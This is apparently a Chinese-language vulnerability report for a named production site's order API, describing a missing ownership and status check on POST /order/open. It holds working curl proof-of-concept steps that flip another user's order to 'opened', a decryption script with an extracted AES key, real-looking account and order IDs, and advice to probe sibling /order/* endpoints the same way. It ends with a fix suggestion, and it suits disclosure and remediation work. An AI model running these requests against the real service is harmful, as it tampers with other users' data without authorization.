# nanac `POST /order/open?id=<orderId>` 缺归属/状态校验（跨用户置 opened）

## 前置条件
- 目标可达；本机有代理时加 `--noproxy '*'`，并固定 `--http1.1`。
- 两个普通注册账号（`admin=false` 即可），各持 Bearer accessToken：
  - A = 受害者
  - B = 攻击者
- 已知 A 名下任一盲盒订单 id（20 位数字）。来源：`POST /order/all`、`/mintOrder/all` 等缺省 `query.userId` 的列表接口（响应 AES-128-ECB，解密后取 `id`）。
- 响应体加密 key：从前端生产包现取（本次为 32 位 hex `6DF3AE10ADB6B41405DE92C1300CEA6A`，路由原文在 `chunk_3779.a6311f15.js`），不要硬编码到工具里。

## 环境变量
```bash
T=https://nanac.memenana.com
UA='<桌面 Chrome UA>'
TA='<A 的 accessToken>'
TB='<B 的 accessToken>'
OID='1569846846405218304'        # A 名下盲盒订单
OID_CANCELLED='1569853014276050944'  # 已被系统置 CANCELLED、winCollectionId=null 的 A 订单
```

## 第 1 步：基线（A 读自己的订单，确认归属与 opened 初值）
```bash
curl -sS --http1.1 --noproxy '*' -A "$UA" \
  -H "Authorization: Bearer $TA" \
  "$T/order/get/$OID" -o og_base.bin -D og_base.hdr
# AES-128-ECB 解密后应为：
# {"id":"1569846846405218304","userId":"38612815","type":"BLIND_BOX",
#  "status":"FINISH","assetId":null,"opened":false}
```

解密（ECB、无 IV；若为 hex/base64 按实际编码调整）：
```python
from Crypto.Cipher import AES
import base64, sys
key = bytes.fromhex('6DF3AE10ADB6B41405DE92C1300CEA6A')
ct  = open('og_base.bin','rb').read().strip()
raw = bytes.fromhex(ct.decode()) if all(c in b'0123456789abcdefABCDEF' for c in ct) else base64.b64decode(ct)
pt  = AES.new(key, AES.MODE_ECB).decrypt(raw)
print(pt.rstrip(b'\x00\x01\x02\x03\x04\x05\x06\x07\x08\x09\x0a\x0b\x0c\x0d\x0e\x0f'))
```

## 第 2 步：跨账户调用（B 的 token 打 A 的订单）
```bash
curl -sS --http1.1 --noproxy '*' -A "$UA" \
  -H "Authorization: Bearer $TB" \
  -H "Content-Length: 0" \
  -X POST "$T/order/open?id=$OID" \
  -o open_B_onA.bin -D open_B_onA.hdr
# 期望：HTTP/1.1 200，Content-Length: 0
```

## 第 3 步：受害方回读（判据所在）
```bash
curl -sS --http1.1 --noproxy '*' -A "$UA" \
  -H "Authorization: Bearer $TA" \
  "$T/order/get/$OID" -o og2_after_B.bin
# 解密后应为 "opened":true，userId 仍 38612815，assetId 仍 null，status 不变
```

## 第 4 步：状态校验对照（未支付 / 已取消订单同样可开）
```bash
curl -sS --http1.1 --noproxy '*' -A "$UA" \
  -H "Authorization: Bearer $TA" -H "Content-Length: 0" \
  -X POST "$T/order/open?id=$OID_CANCELLED" -o og_unpaid.bin -D og_unpaid.hdr
curl -sS --http1.1 --noproxy '*' -A "$UA" \
  -H "Authorization: Bearer $TA" "$T/order/get/$OID_CANCELLED" -o og_unpaid_after.bin
# 解密后：{"status":"CANCELLED","winCollectionId":null,"opened":true}
```

## 判据汇总
| 观测 | 含义 |
| --- | --- |
| 第 2 步 HTTP 200 + 0 字节 | 接口接受非归属方调用（无归属校验） |
| 第 3 步受害方回读 `opened:false→true` | 跨账户写入真实生效（实锤） |
| 第 4 步对 CANCELLED/NOT_PAID 单同样置 true | 也不校验订单状态 |
| 无 token → 401（约 845B 统一鉴权页） | 仅存在登录校验，无对象级鉴权 |
| `id=abc` → 500 `Failed to convert value of type 'java.lang.String' to required type 'java.lang.Long'` | 参数类型校验存在，说明路由真实可达 |
| 不存在 id（如 999999999999999999）→ 200 空体 | 不校验对象存在性，**不可凭 200 判定命中**，必须受害方回读 |

## 影响边界（定级依据，勿夸大）
- 只改写订单展示字段 `opened`；不写 `assetId`、不创建/转移资产、不动余额。
- 同一订单连续 open 3 次后 `POST /asset/all` 资产数 42→42、`assetId` 仍 null → 不重复铸造。
- 危害 = 跨用户状态篡改（用户视角：自己的盲盒显示"已开箱"却无藏品）。
- 同族问题：`/order/hide` 等同批订单写接口同样缺归属校验，可一并排查：把 `/order/*` 下所有带 id 的写接口用 B token 打 A 的对象，再回读验证。

## 常见假阴性
- 走本机代理/代理池导致 TLS 或边缘拦截 → 加 `--noproxy '*'`。
- 只看到 200 空体即判成功，未做受害方回读 → 不成立，必须三步闭环。
- 解密失败把字段判错 → key 从当次前端 bundle 取，确认是 AES-128-ECB 还是其它模式。
- 用管理员 token 测试 → 该问题在普通用户 `admin=false` 下即可复现，无需提权。

## 修复建议
服务端按 `order.userId == 当前登录 uid` 做归属校验，并对 `status` 做状态机白名单（仅允许 PAID/FINISH 且 assetId 已存在的订单开箱），同时对不存在 id 返回 404 而非静默 200。
